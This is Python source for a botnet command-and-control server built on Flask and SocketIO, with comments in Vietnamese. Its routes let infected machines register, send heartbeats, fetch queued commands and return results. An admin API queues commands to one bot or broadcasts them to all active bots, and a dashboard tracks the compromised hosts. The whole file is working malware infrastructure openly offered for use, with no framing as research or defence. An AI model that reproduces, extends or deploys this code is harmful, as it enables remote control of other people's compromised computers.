#!/usr/bin/env python3
"""
Command & Control Server
Server điều khiển botnet tập trung
"""

import os
import sys
import json
import time
import threading
import socket
import datetime
from pathlib import Path
from typing import Dict, Any, List, Optional

# Add parent directory to path
sys.path.append(str(Path(__file__).parent.parent))

from flask import Flask, request, jsonify, render_template, send_file
from flask_socketio import SocketIO, emit

from server.config import ServerConfig
from server.database import Database
from utils.crypto import CryptoUtils
from server.handlers import CommandHandler

# --- Flask Configuration ---
base_dir = Path(__file__).parent.parent
template_dir = base_dir / 'web' / 'templates'
static_dir = base_dir / 'web' / 'static'

# Create directories if they don't exist
template_dir.mkdir(parents=True, exist_ok=True)
static_dir.mkdir(parents=True, exist_ok=True)

# Initialize Flask app
app = Flask(__name__, 
            template_folder=str(template_dir),
            static_folder=str(static_dir))
app.config['SECRET_KEY'] = ServerConfig.API_KEY
app.config['SEND_FILE_MAX_AGE_DEFAULT'] = 0

# Initialize SocketIO
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='eventlet')

# Initialize modules
db = Database()
crypto = CryptoUtils(ServerConfig.ENCRYPTION_KEY)
handler = CommandHandler(db, crypto)

# ============================================================
# ROUTES - Web Interface
# ============================================================

@app.route('/')
def index():
    """Trang chủ C&C Server"""
    try:
        return render_template('index.html')
    except:
        return """
        <html>
        <head><title>BotNet C&C</title></head>
        <body style="font-family:Arial;text-align:center;padding:50px;background:#0a0a1a;color:#e2e8f0;">
            <h1 style="color:#667eea;">🤖 BotNet C&C</h1>
            <p>Server is running</p>
            <a href="/dashboard" style="color:#667eea;">Go to Dashboard</a>
        </body>
        </html>
        """

@app.route('/dashboard')
def dashboard():
    """Dashboard quản lý botnet"""
    try:
        stats = db.get_stats()
        bots = db.get_all_bots()
        return render_template('dashboard.html', stats=stats, bots=bots)
    except Exception as e:
        print(f"Dashboard error: {e}")
        return f"""
        <html>
        <head><title>Dashboard</title></head>
        <body style="font-family:Arial;padding:20px;background:#0a0a1a;color:#e2e8f0;">
            <h1 style="color:#667eea;">📊 Dashboard</h1>
            <p>Total Bots: {len(db.get_all_bots())}</p>
            <p>Active Bots: {db.get_stats().get('active_bots', 0)}</p>
            <a href="/" style="color:#667eea;">← Back</a>
        </body>
        </html>
        """

# ============================================================
# ROUTES - Bot API
# ============================================================

@app.route('/api/register', methods=['POST'])
def register_bot():
    """Đăng ký bot mới"""
    try:
        data = request.json
        bot_id = data.get('bot_id')
        hostname = data.get('hostname')
        ip = data.get('ip')
        os_info = data.get('os')
        version = data.get('version')
        
        if not bot_id:
            return jsonify({'error': 'Missing bot_id'}), 400
        
        # Add bot to database
        success = db.add_bot(bot_id, hostname, ip, os_info, version, data)
        
        if success:
            # Send welcome command
            db.add_command(bot_id, 'info', {})
            
            # Broadcast new bot
            socketio.emit('new_bot', {'bot_id': bot_id, 'hostname': hostname})
            
            return jsonify({
                'status': 'registered',
                'bot_id': bot_id,
                'message': 'Bot registered successfully'
            })
        else:
            return jsonify({'error': 'Registration failed'}), 500
            
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/heartbeat', methods=['POST'])
def heartbeat():
    """Nhận heartbeat từ bot"""
    try:
        data = request.json
        bot_id = data.get('bot_id')
        status = data.get('status', 'active')
        
        if not bot_id:
            return jsonify({'error': 'Missing bot_id'}), 400
        
        # Update bot status
        success = db.update_bot_status(bot_id, status)
        
        # Add log
        db.add_log(bot_id, 'INFO', f'Heartbeat received: {status}')
        
        if success:
            return jsonify({'status': 'ok', 'message': 'Heartbeat received'})
        else:
            return jsonify({'error': 'Update failed'}), 500
            
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/commands', methods=['GET'])
def get_commands():
    """Lấy danh sách lệnh cho bot"""
    try:
        bot_id = request.args.get('bot_id')
        
        if not bot_id:
            return jsonify({'error': 'Missing bot_id'}), 400
        
        # Get pending commands
        commands = db.get_pending_commands(bot_id)
        
        # Format commands
        result = []
        for cmd in commands:
            result.append({
                'id': cmd['id'],
                'command': cmd['command'],
                'params': json.loads(cmd['params']) if cmd['params'] else {}
            })
        
        return jsonify({'commands': result})
        
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/result', methods=['POST'])
def command_result():
    """Nhận kết quả thực thi lệnh từ bot"""
    try:
        data = request.json
        bot_id = data.get('bot_id')
        command_id = data.get('command_id')
        result = data.get('result')
        
        if not bot_id or not command_id:
            return jsonify({'error': 'Missing data'}), 400
        
        # Update command status
        success = db.update_command_status(command_id, 'completed', json.dumps(result))
        
        # Add log
        db.add_log(bot_id, 'INFO', f'Command {command_id} completed')
        
        if success:
            return jsonify({'status': 'ok', 'message': 'Result received'})
        else:
            return jsonify({'error': 'Update failed'}), 500
            
    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ============================================================
# ROUTES - Admin API
# ============================================================

@app.route('/api/bots', methods=['GET'])
def get_bots():
    """Lấy danh sách bot"""
    try:
        status = request.args.get('status')
        bots = db.get_all_bots(status)
        return jsonify({'bots': bots})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/bots/<bot_id>', methods=['DELETE'])
def delete_bot(bot_id):
    """Xóa bot"""
    try:
        success = db.delete_bot(bot_id)
        if success:
            return jsonify({'status': 'ok', 'message': 'Bot deleted'})
        else:
            return jsonify({'error': 'Delete failed'}), 500
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/commands/send', methods=['POST'])
def send_command():
    """Gửi lệnh đến bot"""
    try:
        data = request.json
        bot_id = data.get('bot_id')
        command = data.get('command')
        params = data.get('params', {})
        
        if not bot_id or not command:
            return jsonify({'error': 'Missing data'}), 400
        
        # Handle broadcast
        if bot_id == 'all':
            # Get all active bots
            bots = db.get_all_bots('active')
            count = 0
            for bot in bots:
                success = db.add_command(bot['id'], command, params)
                if success:
                    count += 1
            
            db.add_log('system', 'INFO', f'Broadcast command: {command} to {count} bots')
            return jsonify({
                'status': 'ok',
                'message': f'Command sent to {count} bots'
            })
        
        # Send to specific bot
        success = db.add_command(bot_id, command, params)
        
        if success:
            db.add_log(bot_id, 'INFO', f'Command sent: {command}')
            return jsonify({
                'status': 'ok',
                'message': 'Command sent successfully'
            })
        else:
            return jsonify({'error': 'Failed to send command'}), 500
            
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/stats', methods=['GET'])
def get_stats():
    """Lấy thống kê hệ thống"""
    try:
        stats = db.get_stats()
        return jsonify(stats)
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/logs', methods=['GET'])
def get_logs():
    """Lấy logs hệ thống"""
    try:
        limit = request.args.get('limit', 100, type=int)
        bot_id = request.args.get('bot_id')
        logs = db.get_logs(limit, bot_id)
        return jsonify({'logs': logs})
    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/clear', methods=['POST'])
def clear_data():
    """Xóa tất cả dữ liệu"""
    try:
        # Clear all bots
        bots = db.get_all_bots()
        for bot in bots:
            db.delete_bot(bot['id'])
        
        return jsonify({'success': True, 'message': 'All data cleared'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500

# ============================================================
# WebSocket Events
# ============================================================

@socketio.on('connect')
def handle_connect():
    """Xử lý kết nối WebSocket"""
    print(f'[+] Client connected: {request.sid}')
    emit('connected', {'status': 'ok'})

@socketio.on('disconnect')
def handle_disconnect():
    """Xử lý ngắt kết nối WebSocket"""
    print(f'[-] Client disconnected: {request.sid}')

@socketio.on('get_stats')
def handle_get_stats():
    """Gửi thống kê real-time"""
    stats = db.get_stats()
    emit('stats_update', stats)

@socketio.on('get_bots')
def handle_get_bots():
    """Gửi danh sách bot real-time"""
    bots = db.get_all_bots()
    emit('bots_update', {'bots': bots})

# ============================================================
# Background Tasks
# ============================================================

def cleanup_inactive_bots():
    """Dọn dẹp bot không hoạt động"""
    while True:
        try:
            bots = db.get_all_bots()
            now = datetime.datetime.now()
            
            for bot in bots:
                try:
                    last_seen = datetime.datetime.fromisoformat(bot['last_seen'])
                    if (now - last_seen).total_seconds() > ServerConfig.BOT_TIMEOUT:
                        db.update_bot_status(bot['id'], 'inactive')
                        db.add_log(bot['id'], 'WARNING', 'Bot marked as inactive')
                except:
                    pass
            
            time.sleep(60)  # Check every minute
            
        except Exception as e:
            print(f'[-] Cleanup error: {e}')
            time.sleep(60)

def broadcast_stats():
    """Broadcast thống kê qua WebSocket"""
    while True:
        try:
            stats = db.get_stats()
            socketio.emit('stats_update', stats)
            time.sleep(5)
        except Exception:
            time.sleep(5)

# Start background threads
cleanup_thread = threading.Thread(target=cleanup_inactive_bots, daemon=True)
cleanup_thread.start()

broadcast_thread = threading.Thread(target=broadcast_stats, daemon=True)
broadcast_thread.start()

# ============================================================
# Error Handlers
# ============================================================

@app.errorhandler(404)
def page_not_found(e):
    """Trang 404"""
    try:
        return render_template('404.html'), 404
    except:
        return """
        <html>
        <head><title>404 - Not Found</title></head>
        <body style="font-family:Arial;text-align:center;padding:50px;background:#0a0a1a;color:#e2e8f0;">
            <h1 style="font-size:72px;color:#667eea;">404</h1>
            <h2>Page Not Found</h2>
            <a href="/" style="color:#667eea;">← Go Home</a>
        </body>
        </html>
        """, 404

@app.errorhandler(500)
def internal_server_error(e):
    """Trang 500"""
    try:
        return render_template('500.html'), 500
    except:
        return """
        <html>
        <head><title>500 - Server Error</title></head>
        <body style="font-family:Arial;text-align:center;padding:50px;background:#0a0a1a;color:#e2e8f0;">
            <h1 style="font-size:72px;color:#fc8181;">500</h1>
            <h2>Internal Server Error</h2>
            <a href="/" style="color:#667eea;">← Go Home</a>
        </body>
        </html>
        """, 500

# ============================================================
# Main
# ============================================================

if __name__ == '__main__':
    print(f"""
{ServerConfig.HOST}:{ServerConfig.PORT}
    """)
    
    socketio.run(
        app,
        host=ServerConfig.HOST,
        port=ServerConfig.PORT,
        debug=True,
        allow_unsafe_werkzeug=True
    )